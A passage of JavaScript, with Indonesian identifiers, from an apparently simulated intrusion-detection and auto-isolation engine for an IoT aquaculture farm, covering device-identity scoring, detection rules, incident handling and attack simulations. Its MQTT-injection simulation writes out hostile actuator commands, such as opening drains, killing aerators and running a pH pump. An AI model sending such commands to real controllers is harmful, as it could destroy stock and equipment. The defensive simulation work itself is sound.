      this.opsi.pengamat({ t, perangkatId: p.id, jenis: p.jenis, fitur: x, skor: s, jahat: w.jahat, paketJahat: w.paketJahat,
        jenisSerangan: st.serangan ? st.serangan.jenis : null, aturan: aturan.map((a) => a.kode), dna: dna.mentah, status: p.status,
        tenggang, mode: st.mode, agregat: st.agregat, w, dev: st.dev, profil: this._profilEfektif(p, st) });
    }
    return { pps: aman(pps), kbps: aman(kbps), s };
  }

  /**
   * Kecocokan Device DNA: identitas (MAC, hash firmware, sidik jaringan pasif) + perilaku teramati
   * (topik MQTT vs ACL, pola paket 30 dtk vs profil, protokol/port) dibanding profil terdaftar (0..1).
   * x = fitur jendela geser (null = belum ada data perilaku → komponen pola dianggap sesuai).
   */
  _hitungDna(p, st, w, x) {
    const ref = st.ref;
    if (!ref) return { mentah: 0, komponen: null };
    const portSemua = w.portList.length + w.portEkstra;
    let portSah = 0;
    for (const port of w.portList) if (ref.port.includes(port)) portSah++;
    const k = {
      mac: st.macTeramati === ref.mac ? 1 : 0,
      firmware: st.fwTeramati === ref.fwHash ? 1 : 0,
      sidikJaringan: st.sidikTeramati === ref.sidikJaringan ? 1 : 0,
      topik: w.opsMqtt > 0 ? 1 - Math.min(1, w.acl / w.opsMqtt) : (w.acl > 0 ? 0 : 1),
      pola: x ? Math.exp(-Math.abs(x[0]) / 4) * Math.exp(-Math.abs(x[2]) / 2) * Math.exp(-Math.max(0, st.dev - 1) / 8) : 1,
      protokol: portSemua > 0 ? portSah / portSemua : 1,
    };
    let mentah = 0;
    for (const key of Object.keys(BOBOT_DNA)) {
      k[key] = r3(aman(k[key]));
      mentah += BOBOT_DNA[key] * k[key];
    }
    return { mentah: aman(mentah), komponen: k };
  }

  _perbaruiSidikTeramati(p, st) {
    const kunci = `${st.macTeramati}|${st.fwTeramati}|${st.sidikTeramati}`;
    if (kunci === st.kunciSidik) return;
    st.kunciSidik = kunci;
    const ref = st.ref;
    const cocok = ref && st.macTeramati === ref.mac && st.fwTeramati === ref.fwHash && st.sidikTeramati === ref.sidikJaringan;
    p.dna.sidikTeramati = cocok && p.jenis !== 'asing' ? p.dna.sidik : sidik12(`${kunci}|${p.hostname}`);
  }

  /** Aturan transparan berkeyakinan tinggi (bisa dijelaskan ke juri/operator). */
  _aturan(p, st, w, dna, x = null) {
    const a = [];
    // Laju paket node IoT ≥ 2^5 = 32× profil DNA (jendela geser 30 dtk) → indikasi banjir paket / DoS (tablet operator interaktif dikecualikan)
    if (x && DINILAI_AI.has(p.jenis) && x[0] >= AMBANG_LAJU_LOG2) a.push({ kode: 'LAJU', keyakinan: 0.9, teks: `Laju paket ±${fmt(2 ** x[0], 0)}× profil DNA perangkat — indikasi banjir paket (DoS), rate-limit broker aktif` });
    if (w.decoy > 0) a.push({ kode: 'DECOY', keyakinan: 0.99, teks: `Menyentuh layanan umpan ${w.decoyLayanan.join(', ')} di ${IP_DECOY}` });
    if (w.acl > 0) a.push({ kode: 'ACL', keyakinan: 0.95, teks: `${fmt(w.acl)} pelanggaran ACL broker (${w.aclContoh || 'publish/subscribe di luar izin'})` });
    if (w.luar > 0) a.push({ kode: 'EGRESS', keyakinan: 0.97, teks: `${fmt(w.luar)} upaya koneksi ke IP publik ${w.luarContoh.join(', ')} — diblokir firewall egress` });
    const ref = st.ref;
    if (ref && st.fwTeramati && st.fwTeramati !== ref.fwHash) {
      a.push({ kode: 'FIRMWARE', keyakinan: 0.96, teks: `Hash firmware ${st.fwTeramati} tidak terdaftar (resmi ${ref.fwHash})` });
    } else if (ref && dna.mentah < AMBANG_DNA) {
      const gagal = Object.entries(dna.komponen || {}).filter(([, v]) => v < 0.5).map(([key]) => key);
      a.push({ kode: 'DNA', keyakinan: 0.9, teks: `Device DNA tidak cocok (${fmt(dna.mentah * 100)}%; gagal: ${gagal.join(', ') || '-'})` });
    }
    if (w.gagalAuth >= AMBANG_AUTH) a.push({ kode: 'AUTH', keyakinan: 0.85, teks: `${fmt(w.gagalAuth)} gagal autentikasi dalam ${JENDELA} dtk` });
    return a;
  }

  _klasifikasi(p, w, x, aturan) {
    const ada = (kode) => aturan.some((a) => a.kode === kode);
    const portUnik = w.portList.length + w.portEkstra;
    const tujuanUnik = w.tujuanList.length + w.tujuanEkstra;
    if (ada('FIRMWARE')) return 'FIRMWARE_TIDAK_SAH';
    if (ada('DNA') && p.macKloning) return 'MAC_KLONING';
    if (ada('EGRESS')) return 'EKSFILTRASI';
    if (ada('ACL')) return 'INJEKSI_MQTT';
    if ((ada('DECOY') && w.gagalAuth > 0) || ada('AUTH')) return 'BRUTE_FORCE';
    if (portUnik >= 10 || tujuanUnik >= 6) return 'PEMINDAIAN_PORT';
    if (x[0] >= 5) return 'BANJIR_DOS';
    if (ada('DECOY')) return 'SENTUH_DECOY';
    if (ada('DNA')) return 'DNA_TIDAK_COCOK';
    return 'ANOMALI_TRAFIK';
  }

  _tangani(p, st, t, w, x, s, aturan, pemicuAi) {
    const kategori = this._klasifikasi(p, w, x, aturan);
    const keyakinan = Math.max(pemicuAi ? s : 0, ...aturan.map((a) => a.keyakinan));
    const ins = st.insidenId ? this._insidenMap.get(st.insidenId) : null;
    if (ins && ins.status !== 'DIPULIHKAN') {
      ins.tTerakhir = t;
      ins.jumlahJendela++;
      ins.skor = Math.max(ins.skor, r3(s));
      ins.keyakinan = Math.max(ins.keyakinan, r3(keyakinan));
      for (const a of aturan) if (!ins.bukti.includes(a.kode)) { ins.bukti.push(a.kode); ins.alasan.push(a.teks); }
      if (pemicuAi && !ins.bukti.includes('AI')) {
        ins.bukti.push('AI');
        ins.alasan.push(`Skor Isolation Forest ${fmt(s, 2)} ≥ ambang ${fmt(this.opsi.ambangAnomali, 2)} (${st.debounce} jendela)`);
      }
      ins.sumberDeteksi = this._sumber(ins.bukti);
      if (KATEGORI_INSIDEN[kategori].prioritas < KATEGORI_INSIDEN[ins.jenis].prioritas) {
        ins.jenis = kategori;
        ins.label = KATEGORI_INSIDEN[kategori].label;
        ins.ringkas = this._ringkasInsiden(ins, p);
      }
      if (ins.status === 'DITANGANI') {
        ins.status = 'AKTIF';
        this._insidenAktif.add(ins.id);
        ins.langkah.push({ kode: 'AKTIF_KEMBALI', label: LABEL_LANGKAH.AKTIF_KEMBALI, t, offsetMs: 0, detail: aturan[0]?.teks || 'Skor anomali kembali di atas ambang' });
      }
      if (ins.tindakan === 'DIPANTAU' && this.opsi.isolasiOtomatis && p.jenis !== 'gateway') this._eskalasi(p, st, ins, t);
      return ins;
    }
    return this._buatInsiden(p, st, t, w, x, s, aturan, pemicuAi, kategori, keyakinan);
  }

  _sumber(bukti) {
    const ai = bukti.includes('AI');
    const aturan = bukti.some((b) => b !== 'AI');
    return ai && aturan ? 'AI+ATURAN' : ai ? 'AI' : 'ATURAN';
  }

  _buatInsiden(p, st, t, w, x, s, aturan, pemicuAi, kategori, keyakinan) {
    const id = `INS-${pad(++this._n.insiden, 4)}`;
    const tindakan = p.jenis === 'gateway' || !this.opsi.isolasiOtomatis ? 'DIPANTAU' : p.jenis === 'asing' ? 'BLOKIR' : 'ISOLASI';
    const bukti = aturan.map((a) => a.kode);
    const alasan = aturan.map((a) => a.teks);
    if (pemicuAi) {
      bukti.push('AI');
      alasan.push(`Skor Isolation Forest ${fmt(s, 2)} ≥ ambang ${fmt(this.opsi.ambangAnomali, 2)} (${st.debounce} jendela berturut-turut)`);
    }
    const kontribusi = this.model ? kontribusiJalur(this.model, x) : null;
    const serangan = st.serangan && st.serangan.aktif ? st.serangan : null;
    const ins = {
      id, t, tTerakhir: t, jenis: kategori, label: KATEGORI_INSIDEN[kategori].label,
      perangkatId: p.id, perangkatNama: p.nama, kolamId: p.kolamId ?? null, ip: p.ip, mac: p.mac,
      skor: r3(s), ambang: this.opsi.ambangAnomali, keyakinan: r3(keyakinan), sumberDeteksi: this._sumber(bukti),
      tindakan, status: 'AKTIF', ringkas: '', detail: '', alasan, bukti,
      fitur: this._fiturMenonjol(p, st, w, x, kontribusi),
      kontribusi: kontribusi
        ? kontribusi.map((b, i) => ({ fitur: NAMA_FITUR_ANOMALI[i], label: LABEL_FITUR_ANOMALI[NAMA_FITUR_ANOMALI[i]], bobot: r3(b) }))
          .sort((a, b) => b.bobot - a.bobot)
        : null,
      langkah: [], seranganId: serangan ? serangan.id : null,
      latensiDeteksiDtk: serangan ? Math.max(0, t - serangan.jahatMulaiT) : null,
      jumlahJendela: 1, paketDiblokir: 0,
    };
    ins.ringkas = this._ringkasInsiden(ins, p);
    this.insiden.unshift(ins);
    this._insidenMap.set(id, ins);
    this._insidenAktif.add(id);
    st.insidenId = id;
    p.insidenId = id;
    this._potongInsiden();

    const L = ins.langkah;
    L.push({ kode: 'TERDETEKSI', label: LABEL_LANGKAH.TERDETEKSI, t, offsetMs: 0,
      detail: `${ins.sumberDeteksi === 'AI' ? 'AI Isolation Forest' : ins.sumberDeteksi === 'ATURAN' ? 'Aturan transparan' : 'AI + aturan transparan'}: ${alasan[0] || ''}` });
    L.push({ kode: 'DIANALISIS', label: LABEL_LANGKAH.DIANALISIS, t, offsetMs: this._ms(30, 90),
      detail: `Klasifikasi: ${ins.label}; keyakinan ${fmt(keyakinan * 100)}%; skor IForest ${fmt(s, 2)} (ambang ${fmt(this.opsi.ambangAnomali, 2)})` });
    if (tindakan === 'ISOLASI') this._isolasi(p, st, ins, t);
    else if (tindakan === 'BLOKIR') this._blokir(p, st, ins, t);
    else L.push({ kode: 'DIPANTAU', label: LABEL_LANGKAH.DIPANTAU, t, offsetMs: this._ms(100, 160),
      detail: p.jenis === 'gateway' ? 'Gateway adalah penegak kebijakan — hanya dipantau' : 'Isolasi otomatis nonaktif — perangkat tidak diputus, operator diminta meninjau' });
    L.push({ kode: 'NOTIFIKASI_ADMIN', label: LABEL_LANGKAH.NOTIFIKASI_ADMIN, t, offsetMs: this._ms(650, 1100),
      detail: 'Pusat Notifikasi (kritis) + MQTT tambak/keamanan/alert + LED Security Alert & buzzer gateway' });
    ins.detail = this._detailInsiden(ins, p);

    const teksTindakan = { ISOLASI: 'ACL dicabut + VLAN karantina', BLOKIR: 'diblokir (sinkhole decoy → deauth)', DIPANTAU: 'hanya dipantau' }[tindakan];
    this.ctx.notif({
      kategori: 'keamanan', level: 'kritis', judul: ins.ringkas,
      isi: `${alasan[0] || ins.label} · Tindakan: ${teksTindakan} · ${p.ip} (${p.mac}) · ${id}`,
      sumber: p.id, kolamId: p.kolamId ?? null, kunci: `keamanan:${id}`, aksi: { id: 'keamanan', label: 'Buka Keamanan Siber' },
    });
    this.ctx.mqtt('tambak/keamanan/alert', 'gateway→admin', {
      insiden: id, jenis: kategori, perangkat: p.id, kolam: p.kolamId ?? null, ip: p.ip, skor: r3(s),
      keyakinan: r3(keyakinan), tindakan, bukti,
    }, false);
    this.ctx.log('kritis', `${id} ${ins.ringkas}. ${alasan[0] || ''}`, 'keamanan');
    if (serangan && serangan.terdeteksiT == null) {
      serangan.terdeteksiT = t;
      serangan.insidenId = id;
      serangan.latensiDeteksiDtk = ins.latensiDeteksiDtk;
      serangan.ditindakT = tindakan === 'DIPANTAU' ? null : t;
    }
    return ins;
  }

  _ms(a, b) { return Math.round(a + (b - a) * this.rng()); }

  _isolasi(p, st, ins, t) {
    p.status = 'TERISOLASI';
    p.vlan = VLAN.karantina;
    p.aclAktif = false;
    p.karantina = { sejakT: t, insidenId: ins.id, vlan: VLAN.karantina, mode: 'failsafe-lokal' };
    const L = ins.langkah;
    L.push({ kode: 'ACL_DICABUT', label: LABEL_LANGKAH.ACL_DICABUT, t, offsetMs: this._ms(100, 180),
      detail: `Izin pub/sub "${p.mqttClientId}" dicabut di broker Mosquitto; sesi MQTT diputus` });
    L.push({ kode: 'VLAN_KARANTINA', label: LABEL_LANGKAH.VLAN_KARANTINA, t, offsetMs: this._ms(250, 480),
      detail: `${p.mac} dipindah ke VLAN ${VLAN.karantina} — hanya kanal karantina terverifikasi ke gateway` });
    if (p.kolamId != null) {
      L.push({ kode: 'FAILSAFE_LOKAL', label: LABEL_LANGKAH.FAILSAFE_LOKAL, t, offsetMs: this._ms(500, 700),
        detail: `Kolam ${p.kolamId} → SECURITY_ISOLATION: drain tutup, dosing off, aerator NORMAL, jadwal pakan ditahan` });
    }
    this.ctx.mqtt('tambak/keamanan/acl', 'gateway→broker', { aksi: 'CABUT', clientId: p.mqttClientId, vlan: VLAN.karantina, insiden: ins.id }, true);
    this.ctx.peristiwa('ISOLASI_NODE', { perangkatId: p.id, kolamId: p.kolamId ?? null, alasan: ins.ringkas, insidenId: ins.id });
  }

  _blokir(p, st, ins, t) {
    p.status = 'DIBLOKIR';
    p.vlan = VLAN.karantina;
    p.aclAktif = false;
    p.karantina = { sejakT: t, insidenId: ins.id, vlan: VLAN.karantina, mode: 'sinkhole-decoy' };
    const L = ins.langkah;
    L.push({ kode: 'ACL_DICABUT', label: LABEL_LANGKAH.ACL_DICABUT, t, offsetMs: this._ms(100, 180),
      detail: `Semua akses ${p.mac} ke broker & aset LAN ditolak (MAC + sidik jaringan)` });
    L.push({ kode: 'VLAN_KARANTINA', label: LABEL_LANGKAH.VLAN_KARANTINA, t, offsetMs: this._ms(250, 480),
      detail: `Dialihkan ke VLAN ${VLAN.karantina} (sinkhole ke decoy) untuk merekam aktivitas, deauth ≤ ${DEAUTH_SETELAH_DTK} dtk` });
  }

  _deauth(p, st, t) {
    p.online = false;
    const ins = st.insidenId ? this._insidenMap.get(st.insidenId) : null;
    if (ins && !ins.langkah.some((l) => l.kode === 'DEAUTH')) {
      ins.langkah.push({ kode: 'DEAUTH', label: LABEL_LANGKAH.DEAUTH, t, offsetMs: 0,
        detail: `Frame deauth 802.11 dikirim; MAC ${p.mac} + sidik jaringan masuk daftar hitam AP` });
    }
    this.ctx.log('info', `Perangkat asing ${p.ip} (${p.mac}) di-deauth & masuk daftar hitam Wi-Fi.`, 'keamanan');
  }

  _eskalasi(p, st, ins, t) {
    ins.tindakan = p.jenis === 'asing' ? 'BLOKIR' : 'ISOLASI';
    ins.langkah.push({ kode: 'TERDETEKSI', label: 'Dieskalasi (isolasi otomatis aktif kembali)', t, offsetMs: 0, detail: 'Bukti masih berlanjut' });
    if (ins.tindakan === 'ISOLASI') this._isolasi(p, st, ins, t); else this._blokir(p, st, ins, t);
    ins.ringkas = this._ringkasInsiden(ins, p);
    this.ctx.notif({ kategori: 'keamanan', level: 'kritis', judul: ins.ringkas, isi: `Eskalasi ${ins.id}: ${ins.alasan[0] || ''}`,
      sumber: p.id, kolamId: p.kolamId ?? null, kunci: `keamanan:${ins.id}:eskalasi`, aksi: { id: 'keamanan', label: 'Buka Keamanan Siber' } });
    this.ctx.log('kritis', `${ins.id} dieskalasi: ${ins.ringkas}`, 'keamanan');
  }

  _ringkasInsiden(ins, p) {
    const label = ins.label.charAt(0).toLowerCase() + ins.label.slice(1);
    if (ins.tindakan === 'ISOLASI') return `${p.nama} diisolasi otomatis — ${label}`;
    if (ins.tindakan === 'BLOKIR') return `Perangkat asing ${p.ip} diblokir — ${label}`;
    return `${ins.label} terdeteksi pada ${p.nama} (hanya dipantau)`;
  }

  _detailInsiden(ins, p) {
    const sumber = { AI: 'Isolation Forest', ATURAN: 'aturan transparan', 'AI+ATURAN': 'aturan transparan + Isolation Forest' }[ins.sumberDeteksi];
    const fitur = ins.fitur.length ? ` Fitur menonjol: ${ins.fitur.map((f) => f.teks).join('; ')}.` : '';
    const tindakan = {
      ISOLASI: `ACL broker dicabut, ${p.mac} dipindah ke VLAN ${VLAN.karantina}${p.kolamId != null ? `, kolam ${p.kolamId} masuk failsafe lokal (SECURITY_ISOLATION)` : ''}. Perintah jaringan (dashboard/cloud) ditolak; kontrol fisik terverifikasi di gateway tetap tersedia.`,
      BLOKIR: `Akses ke broker & aset LAN ditolak, lalu lintas dialihkan ke sinkhole decoy untuk perekaman, kemudian deauth Wi-Fi & daftar hitam MAC.`,
      DIPANTAU: 'Tidak diisolasi (isolasi otomatis nonaktif / gateway); operator diminta meninjau.',
    }[ins.tindakan];
    return `Terdeteksi oleh ${sumber} (skor ${fmt(ins.skor, 2)}, keyakinan ${fmt(ins.keyakinan * 100)}%). Bukti: ${ins.alasan.join('; ')}.${fitur} Tindakan: ${tindakan}`;
  }

  /** Fitur dengan simpangan robust terbesar terhadap data normal pelatihan (penjelasan AI). */
  _fiturMenonjol(p, st, w, x, kontribusi) {
    const stat = this.infoModel && this.infoModel.statistikFitur;
    const kandidat = [];
    for (let i = 0; i < x.length; i++) {
      const med = stat ? stat.median[i] : 0;
      const skala = stat ? Math.max(0.1, 1.4826 * stat.mad[i]) : 1;
      const z = (x[i] - med) / skala;
      if (Math.abs(z) >= 3) kandidat.push({ i, z });
    }
    kandidat.sort((a, b) => Math.abs(b.z) - Math.abs(a.z));
    return kandidat.slice(0, 3).map(({ i, z }) => ({
      fitur: NAMA_FITUR_ANOMALI[i], label: LABEL_FITUR_ANOMALI[NAMA_FITUR_ANOMALI[i]], nilai: x[i], z: r1(aman(z)),
      teks: this._teksFitur(i, p, st), kontribusi: kontribusi ? r3(kontribusi[i]) : null,
    }));
  }

  /** Teks penjelasan fitur i (nilai agregat jendela geser 30 dtk vs profil DNA). */
  _teksFitur(i, p, st) {
    const prof = this._profilEfektif(p, st);
    const a = st.agregat || { pps: 0, kbps: 0, bpp: 0, portUnik: 0, tujuanUnik: 0, gagalAuth: 0, acl: 0, luar: 0, durasiDtk: TENGGANG_DTK };
    const dur = `${fmt(a.durasiDtk)} dtk terakhir`;
    switch (i) {
      case 0: return `${fmt(a.pps, a.pps < 10 ? 1 : 0)} paket/dtk (${fmt(a.pps / Math.max(0.01, prof.pps), a.pps / Math.max(0.01, prof.pps) < 10 ? 1 : 0)}× profil DNA ${fmt(prof.pps, 2)})`;
      case 1: return `${fmt(a.kbps, a.kbps < 10 ? 1 : 0)} kbps (profil ${fmt(prof.kbps, 1)} kbps)`;
      case 2: return `${fmt(a.bpp)} B/paket (profil ${fmt(prof.ukuranPaketB)} B)`;
      case 3: return `${fmt(a.portUnik)} port tujuan unik dalam ${dur}`;
      case 4: return `${fmt(a.tujuanUnik)} alamat tujuan unik dalam ${dur}`;
      case 5: return `${fmt(a.gagalAuth)} gagal autentikasi dalam ${dur}`;
      case 6: return `${fmt(a.acl)} pelanggaran ACL broker dalam ${dur}`;
      case 7: return `${fmt(a.luar)} upaya koneksi ke IP publik dalam ${dur}`;
      default: return `deviasi interval publish ${fmt(st.dev, 1)} dtk (profil ${fmt(prof.intervalDtk)} dtk)`;
    }
  }

  _perbaruiStatus(p, st, s, dna, adaBukti) {
    if (p.status === 'TERISOLASI' || p.status === 'DIBLOKIR') return;
    const curiga = adaBukti || (DINILAI_AI.has(p.jenis) && s >= this.opsi.ambangAnomali) || (dna.komponen && dna.mentah < 0.8);
    if (curiga) { st.bersih = 0; p.status = 'MENCURIGAKAN'; return; }
    st.bersih++;
    if (p.jenis === 'asing') { if (p.status !== 'MENCURIGAKAN' || st.bersih >= 3) p.status = 'BARU'; return; }
    if (p.status === 'OFFLINE' || p.status === 'BARU' || (p.status === 'MENCURIGAKAN' && st.bersih >= 3)) p.status = 'TERVERIFIKASI';
  }

  _perbaruiPercaya(p, st) {
    const ambang = this.opsi.ambangAnomali;
    const kenormalan = !DINILAI_AI.has(p.jenis) ? 1 : 1 - batas((st.skorEwma - 0.5) / Math.max(0.05, ambang - 0.5), 0, 1);
    const dasarDna = st.ref ? st.kecocokanEwma : 0.2;
    let v = 100 * (0.55 * dasarDna + 0.45 * kenormalan);
    const plafon = { TERISOLASI: 25, DIBLOKIR: 5, BARU: 45, MENCURIGAKAN: 70 }[p.status];
    if (plafon != null) v = Math.min(v, plafon);
    p.skorPercaya = Math.round(batas(aman(v), 0, 100));
  }

  _umumkanPerangkatBaru(p, st) {
    st.diumumkan = true;
    this.ctx.notif({
      kategori: 'keamanan', level: 'peringatan', judul: 'Perangkat baru tidak dikenal di Wi-Fi tambak',
      isi: `${p.ip} · ${p.mac} (${p.vendor}) · hostname "${p.hostname}" — belum terdaftar Device DNA; akses broker ditahan sampai disetujui admin.`,
      sumber: p.id, kolamId: null, kunci: `perangkat-baru:${p.mac}`, aksi: { id: 'keamanan', label: 'Tinjau perangkat' },
    });
    this.ctx.log('peringatan', `Device DNA: perangkat baru ${p.ip} (${p.mac}, ${p.vendor}) terdeteksi — status BARU.`, 'keamanan');
  }

  _rapikanInsiden(t) {
    for (const id of this._insidenAktif) {
      const ins = this._insidenMap.get(id);
      if (!ins) { this._insidenAktif.delete(id); continue; }
      const st = this._st.get(ins.perangkatId);
      const sepi = !st ? Infinity : t - st.buktiT;
      if (sepi >= (ins.tindakan === 'DIPANTAU' ? 30 : 15)) {
        ins.status = 'DITANGANI';
        const detail = ins.tindakan === 'ISOLASI'
          ? 'Ancaman terkendali — node tetap di karantina sampai operator menekan Pulihkan'
          : ins.tindakan === 'BLOKIR' ? 'Ancaman terkendali — perangkat asing tetap di daftar hitam'
            : 'Aktivitas berhenti; perangkat tidak diisolasi (hanya dipantau)';
        ins.langkah.push({ kode: 'TERKENDALI', label: LABEL_LANGKAH.TERKENDALI, t, offsetMs: 0, detail });
        this._insidenAktif.delete(id);
      }
    }
  }

  _potongInsiden() {
    while (this.insiden.length > MAKS.insiden) {
      let idx = -1;
      for (let i = this.insiden.length - 1; i >= 0; i--) {
        const ins = this.insiden[i];
        const p = this._peta.get(ins.perangkatId);
        if (ins.status === 'DIPULIHKAN' || (ins.status === 'DITANGANI' && (!p || p.insidenId !== ins.id || p.status !== 'TERISOLASI'))) { idx = i; break; }
      }
      if (idx < 0) break;
      const [hapus] = this.insiden.splice(idx, 1);
      this._insidenMap.delete(hapus.id);
    }
  }

  // =========================================================
  // Siklus serangan simulasi
  // =========================================================
  _majukanSerangan(t) {
    for (const s of [...this.serangan]) {
      const meta = JENIS_SERANGAN[s.jenis];
      const u = t - s.mulaiT;
      const fase = meta.fase.find((f) => u > f.dari && u <= f.sampai) || meta.fase[meta.fase.length - 1];
      s.fase = fase.nama;
      if (u >= s.durasiDtk) this._selesaiSerangan(s, t);
    }
  }

  _selesaiSerangan(s, t) {
    s.aktif = false;
    s.selesaiT = t;
    s.fase = 'Selesai';
    s.hasil = s.insidenId
      ? `Terdeteksi ${fmt(s.latensiDeteksiDtk)} dtk setelah aktivitas jahat dimulai (${s.insidenId})`
      : 'Tidak memicu insiden';
    for (const id of [s.targetId, s.penyerangId]) {
      if (!id) continue;
      const p = this._peta.get(id);
      const st = this._st.get(id);
      if (!p || !st || st.serangan !== s) continue;
      st.serangan = null;
      if (id === s.targetId) st.intervalAktual = null; // implan firmware (bila ada) menjadi diam
      if (id === s.penyerangId && p.online) {
        if (p.status === 'DIBLOKIR') this._deauth(p, st, t);
        else { p.online = false; this.ctx.log('info', `Perangkat asing ${p.ip} meninggalkan jaringan.`, 'keamanan'); }
      }
    }
    this.serangan = this.serangan.filter((x) => x !== s);
    this._stSerangan.delete(s.id);
    this.riwayatSerangan.unshift(s);
    if (this.riwayatSerangan.length > MAKS.riwayatSerangan) this.riwayatSerangan.pop();
    this.ctx.log('info', `Simulasi serangan "${s.label}" selesai — ${s.hasil}.`, 'keamanan');
  }

  _ipBebas(r) {
    const terpakai = new Set(this.perangkat.map((p) => p.ip));
    for (let i = 0; i < 50; i++) {
      const ip = `192.168.50.${150 + Math.floor(90 * r())}`;
      if (!terpakai.has(ip)) return ip;
    }
    return '192.168.50.240';
  }

  _buatPerangkatAsing(s, sx, klonDari) {
    const r = sx.rng;
    const t = this.ctx.waktu();
    // batasi jumlah perangkat asing tersimpan: buang yang paling lama & sudah offline
    const asing = this.perangkat.filter((p) => p.jenis === 'asing' && !p.online);
    while (this.perangkat.filter((p) => p.jenis === 'asing').length >= MAKS.asing && asing.length) {
      const lama = asing.shift();
      this.perangkat = this.perangkat.filter((p) => p !== lama);
      this._peta.delete(lama.id);
      this._st.delete(lama.id);
    }
    const n = ++this._n.asing;
    const v = pilih(r, VENDOR_PENYERANG);
    const p = {
      id: `asing-${pad(n, 2)}`, nama: klonDari ? `Klon MAC ${klonDari.nama}` : 'Perangkat tak dikenal', jenis: 'asing',
      jenisLabel: LABEL_JENIS_PERANGKAT.asing, kolamId: null,
      ip: klonDari ? klonDari.ip : this._ipBebas(r), mac: klonDari ? klonDari.mac : macAcak(r, v.oui),
      vendor: klonDari ? `${klonDari.vendor} (MAC ditiru)` : v.vendor,
      hostname: klonDari ? klonDari.hostname : pilih(r, HOSTNAME_PENYERANG),
      firmware: { versi: 'tidak diketahui', hash: null, hashResmi: klonDari ? klonDari.firmware.hashResmi : null, cocok: false },
      mqttClientId: null, topikIzin: { pub: [], sub: [] },
      pola: { intervalDtk: 0, ukuranPaketB: 0, protokol: [], ppsRata: 0, kbpsRata: 0 },
      dna: { sidik: klonDari ? klonDari.dna.sidik : null, sidikTeramati: null, sidikJaringan: `${SIDIK.linux} · JA3 ${ja3('linux')}`,
        kecocokan: 0, kecocokanJendela: 0, komponen: null },
      status: 'BARU', skorPercaya: 20, skorAnomali: 0, online: true, terakhirTerlihat: t, rssiDbm: -60 - Math.round(10 * r()),
      terdaftar: false, vlan: VLAN.produksi, aclAktif: false, karantina: null, lalu: laluKosong(), riwayat: [], fitur: null,
      alasan: [], insidenId: null, macKloning: Boolean(klonDari), meniru: klonDari ? klonDari.id : null, seranganId: s.id,
    };
    const stKlon = klonDari ? this._st.get(klonDari.id) : null;
    const st = this._stateBaru(p, stKlon ? stKlon.ref : null);
    st.macTeramati = p.mac;
    st.fwTeramati = null; // tidak mampu memberi atestasi firmware bertanda tangan
    st.sidikTeramati = p.dna.sidikJaringan;
    st.kecocokanEwma = 0;
    st.onlineSebelum = true;
    st.serangan = s;
    this.perangkat.push(p);
    this._peta.set(p.id, p);
    this._st.set(p.id, st);
    return p;
  }

  /**
   * Mulai simulasi serangan (berhenti sendiri sesuai timeline).
   * @param {'portScan'|'perangkatAsing'|'injeksiMqtt'|'banjirDos'|'eksfiltrasi'|'bruteForceDecoy'|'firmwareTidakSah'} jenis
   * @param {string|number|null} target id perangkat ('esp32-kolam2'), nomor kolam (2), atau null (default kolam 2 / kolam 1 prototipe)
   * @returns {{ok:boolean, alasan?:string, id?:string, jenis?:string, label?:string, targetId?:string|null, kolamId?:number|null,
   *            penyerangId?:string|null, mulaiT?:number, jahatMulaiT?:number, selesaiT?:number, pesan?:string}}
   */
  serang(jenis, target = null) {
    const meta = JENIS_SERANGAN[jenis];
    if (!meta) return { ok: false, alasan: `Jenis serangan tidak dikenal: ${jenis}` };
    if (this.serangan.some((s) => s.jenis === jenis)) return { ok: false, alasan: `Simulasi "${meta.label}" masih berjalan` };
    const t = this.ctx.waktu();
    let targetP = null;
    if (meta.target === 'node') {
      const bawaan = this.opsi.kolamIds.includes(2) ? 2 : this.opsi.kolamIds[0];
      targetP = this._cari(target == null ? bawaan : target);
      if (!targetP || (targetP.jenis !== 'node-kolam' && targetP.jenis !== 'node-limbah')) {
        return { ok: false, alasan: `Target "${target}" bukan node ESP32 terdaftar` };
      }
      if (!targetP.online) return { ok: false, alasan: `${targetP.nama} sedang offline — serangan tidak dapat disimulasikan` };
      if (targetP.status === 'TERISOLASI') return { ok: false, alasan: `${targetP.nama} sudah dalam karantina — pulihkan dulu` };
      if (this.serangan.some((s) => s.targetId === targetP.id)) return { ok: false, alasan: `${targetP.nama} sedang menjadi target simulasi lain` };
    }
    const n = ++this._n.serangan;
    const s = {
      id: `SRG-${pad(n, 3)}`, jenis, label: meta.label, targetId: targetP ? targetP.id : null, kolamId: targetP ? targetP.kolamId : null,
      penyerangId: null, ipPenyerang: null, macPenyerang: null, mulaiT: t, jahatMulaiT: t + meta.jahatDariDtk,
      selesaiT: t + meta.durasiDtk, durasiDtk: meta.durasiDtk, fase: meta.fase[0].nama, aktif: true,
      terdeteksiT: null, ditindakT: null, insidenId: null, latensiDeteksiDtk: null, hasil: null,
    };
    const sx = {
      rng: this.ctx.buatRng(`serangan-${n}`), decoyDisentuh: false, konflikDicatat: false, loginSukses: false, kredSukses: null,
      iKred: 0, iCmd: 0, fwDitanam: false, hashJahat: null, tLogMqtt: -1e9, topikSasaran: [], payload: [],
    };
    this._stSerangan.set(s.id, sx);
    if (meta.target === 'global' || jenis === 'perangkatAsing') {
      const pa = this._buatPerangkatAsing(s, sx, jenis === 'perangkatAsing' ? targetP : null);
      s.penyerangId = pa.id;
      s.ipPenyerang = pa.ip;
      s.macPenyerang = pa.mac;
    }
    if (targetP && jenis !== 'perangkatAsing') {
      const st = this._st.get(targetP.id);
      st.serangan = s;
      s.ipPenyerang = targetP.ip;
      s.macPenyerang = targetP.mac;
    }
    if (jenis === 'injeksiMqtt') {
      const lain = this.opsi.kolamIds.filter((k) => k !== targetP.kolamId);
      sx.topikSasaran = lain.length ? lain.map((k) => `tambak/kolam${k}/cmd`) : ['tambak/limbah/cmd', 'tambak/gateway/cmd'];
      sx.payload = [{ servo: 'BUKA', durasi_ms: 60000 }, { aerator: 'MATI' }, { drain: 'BUKA' }, { pompa_ph_down: 'ON', durasi_ms: 30000 }];
    }
    if (jenis === 'firmwareTidakSah') sx.hashJahat = `sha256:${heksAcak(sx.rng, 12)}`;
    this.serangan.push(s);
    const sasaran = targetP ? targetP.nama : 'jaringan lokal';
    this.ctx.sarankanKecepatan(10, `Simulasi serangan "${meta.label}" — diperlambat agar deteksi & isolasi terlihat`);
    this.ctx.log('peringatan', `Simulasi serangan "${meta.label}" dimulai (sasaran: ${sasaran}) — ${s.id}.`, 'keamanan');
    return {
      ok: true, id: s.id, jenis, label: meta.label, targetId: s.targetId, kolamId: s.kolamId, penyerangId: s.penyerangId,
